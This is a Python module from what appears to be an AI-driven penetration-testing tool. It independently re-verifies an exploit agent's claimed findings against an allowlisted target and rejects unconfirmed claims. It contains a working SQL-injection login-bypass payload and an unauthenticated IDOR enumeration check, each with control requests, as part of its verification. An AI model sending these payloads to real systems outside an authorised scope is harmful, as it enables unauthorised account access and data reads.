"""
Validator node: independently re-verifies each exploit agent's claimed
success before it is allowed into the report. Milestone 4 — the project's
core differentiator.

Why this node exists
--------------------
An LLM-driven exploit agent will confidently claim success on things that
aren't real: a verbose error page that *looks* like a SQL error but isn't; a
200 response that isn't actually the injected payload taking effect. If the
report trusted the exploit agent's own ``claimed_success``/``evidence``, those
would land as real findings. They are precisely the false positives the eval
harness's trap scenarios (e.g. eval/scenarios/juice-shop-trap-01.yaml) are
built to bait.

So the validator does NOT trust the exploit agent. It ignores
``attempt.claimed_success`` as proof and ignores the free-text
``attempt.evidence`` entirely. It re-runs its own independent, deterministic
check against the live target and confirms the *effect* of the exploit, not
the *appearance* of one. The check is differential wherever possible: the
injection/attack must produce the impact signal AND a control request that is
NOT a valid attack must fail to produce it. An endpoint that returns the same
"success-looking" response to everything (the classic false-positive source)
therefore cannot be confirmed.

Guardrail discipline (same as every other stage)
-------------------------------------------------
The target passes through tools/allowlist.py before any network call, and the
host used for the independent requests is the one the allowlist *resolved* —
never a raw free-text string from LLM output. OutOfScopeError propagates
uncaught, exactly like tools/nmap_tool.scan_target, because a swallowed
scope violation is indistinguishable from "checked and found nothing."

Fail closed, no hedging
-----------------------
``independently_confirmed`` is a bool — there is no partial/maybe outcome
here. If the independent check cannot positively reproduce impact (target
unreachable, no verifier registered for the vuln class, control request also
"succeeds", or the impact signal is absent) the claim is REJECTED. A rejected
claim never reaches the report as a finding. This is deliberate: a "partial"
hedge on a trap scenario scores as a false positive (see eval/scorer.py), so
the validator must never offer one.
"""

from __future__ import annotations

import json
import logging
import re
import urllib.error
import urllib.request
from dataclasses import dataclass
from typing import Callable

from tools.allowlist import Allowlist
from agents.state import ExploitAttempt, ValidationResult

logger = logging.getLogger("agents.validator")

_CWE_RE = re.compile(r"CWE-\d+", re.IGNORECASE)

# Body substrings that indicate an authenticated/session-granted response.
_AUTH_SIGNALS = ("token", "authentication", "bearer", "set-cookie")


class _Unreachable(Exception):
    """Target did not respond — distinct from a real HTTP error response,
    which is itself a valid signal we want to inspect."""


@dataclass(frozen=True)
class _HttpResult:
    status: int
    body: str


def _http_request(
    method: str,
    url: str,
    json_body: dict | None = None,
    timeout_seconds: float = 6.0,
) -> _HttpResult:
    """Minimal stdlib HTTP client (no extra dependency, same discipline as
    tools/http_probe.py). A 4xx/5xx is returned as an _HttpResult because a
    401/500 is signal, not a transport failure. Only a genuine
    "didn't respond" raises _Unreachable."""
    data = json.dumps(json_body).encode() if json_body is not None else None
    headers = {"User-Agent": "recon-agent-validator/0.1"}
    if data is not None:
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout_seconds) as resp:
            return _HttpResult(resp.status, resp.read(65536).decode("utf-8", "replace"))
    except urllib.error.HTTPError as exc:  # 4xx/5xx — a response we want
        return _HttpResult(exc.code, exc.read(65536).decode("utf-8", "replace"))
    except (urllib.error.URLError, TimeoutError, ConnectionError, OSError) as exc:
        raise _Unreachable(str(exc)) from exc


def _looks_authenticated(res: _HttpResult) -> bool:
    return res.status == 200 and any(s in res.body.lower() for s in _AUTH_SIGNALS)


# --- Per-vuln-class independent verifiers -------------------------------
# Each returns (confirmed, method, notes). They must never raise for a merely
# unreachable/erroring target — that is a "could not confirm", i.e. reject.

def _verify_sqli_auth_bypass(host: str, port: int, attempt: ExploitAttempt):
    """Independent differential check for login-bypass SQLi (CWE-89).

    Confirmed iff an injection payload authenticates AND a control payload —
    quote-bearing but logically non-bypassing — does NOT. This defeats both
    the trap (injection only yields a verbose error, never a session) and an
    endpoint that happens to 200 everything.
    """
    path = getattr(attempt, "target_path", None) or "/rest/user/login"
    url = f"http://{host}:{port}{path}"
    inject = {"email": "' OR 1=1--", "password": "x"}
    control = {"email": "zzz' OR '1'='2", "password": "x"}
    method = "sqli-auth-bypass:differential-login"
    try:
        inj_res = _http_request("POST", url, inject)
        ctl_res = _http_request("POST", url, control)
    except _Unreachable as exc:
        return False, method, f"target unreachable, cannot confirm: {exc}"

    inj_auth = _looks_authenticated(inj_res)
    ctl_auth = _looks_authenticated(ctl_res)
    if inj_auth and not ctl_auth:
        return True, method, (
            f"injection authenticated (HTTP {inj_res.status}) while non-bypassing "
            f"control did not (HTTP {ctl_res.status}): real auth bypass reproduced"
        )
    if inj_auth and ctl_auth:
        return False, method, (
            "control payload also authenticated — endpoint grants a session "
            "indiscriminately, not a confirmable injection (false-positive shape)"
        )
    return False, method, (
        f"injection did not yield a session (HTTP {inj_res.status}); a "
        f"verbose/error response is not confirmation of impact"
    )


def _verify_idor(host: str, port: int, attempt: ExploitAttempt):
    """Independent check for IDOR (CWE-639): confirm unauthenticated
    enumeration reads distinct owners' records, with a 404 control proving
    the endpoint is not a blanket-200."""
    base = getattr(attempt, "target_path", None) or "/orders"
    url = lambda i: f"http://{host}:{port}{base}/{i}"
    method = "idor:unauth-object-enumeration"
    try:
        a = _http_request("GET", url(1))
        b = _http_request("GET", url(2))
        missing = _http_request("GET", url(999999))
    except _Unreachable as exc:
        return False, method, f"target unreachable, cannot confirm: {exc}"

    if a.status == 200 and b.status == 200 and a.body != b.body and missing.status == 404:
        return True, method, (
            "read two distinct records unauthenticated (ids 1,2 → 200, distinct "
            "bodies; id 999999 → 404): direct object reference reproduced"
        )
    return False, method, (
        f"could not reproduce unauthenticated enumeration "
        f"(ids 1,2 → {a.status},{b.status}; missing → {missing.status})"
    )


# CWE prefix -> verifier. Add a vuln class here as the exploit agent learns to
# claim it; an unlisted class is rejected (fail closed), never guessed.
_VERIFIERS: dict[str, Callable] = {
    "CWE-89": _verify_sqli_auth_bypass,
    "CWE-639": _verify_idor,
}


def _cwe_of(attempt: ExploitAttempt) -> str | None:
    match = _CWE_RE.search(attempt.vulnerability.cwe or "")
    return match.group(0).upper() if match else None


def validate_exploit(
    allowlist: Allowlist,
    attempt: ExploitAttempt,
    host: str,
    port: int,
) -> ValidationResult:
    """Independently re-verify one exploit attempt's claimed success.

    Routes the target through the allowlist chokepoint (OutOfScopeError
    propagates), dispatches to the verifier for the attempt's CWE class, and
    returns a ValidationResult whose ``independently_confirmed`` reflects the
    validator's OWN reproduction — not the exploit agent's claim or evidence.
    """
    # Chokepoint: raises OutOfScopeError before any request. Use the host the
    # allowlist resolved, not the raw input string.
    matched = allowlist.check(host, port)
    resolved_host = matched.host

    if attempt.claimed_success is not True:
        return ValidationResult(
            exploit_attempt=attempt,
            independently_confirmed=False,
            validation_method="none",
            notes="exploit agent claimed no success; nothing to validate",
        )

    cwe = _cwe_of(attempt)
    verifier = _VERIFIERS.get(cwe) if cwe else None
    if verifier is None:
        return ValidationResult(
            exploit_attempt=attempt,
            independently_confirmed=False,
            validation_method="none",
            notes=f"no independent verifier registered for {cwe!r}; rejecting claim",
        )

    confirmed, method, notes = verifier(resolved_host, port, attempt)
    logger.info(
        "validation cwe=%s host=%s port=%s confirmed=%s method=%s",
        cwe, resolved_host, port, confirmed, method,
    )
    return ValidationResult(
        exploit_attempt=attempt,
        independently_confirmed=confirmed,
        validation_method=method,
        notes=notes,
    )
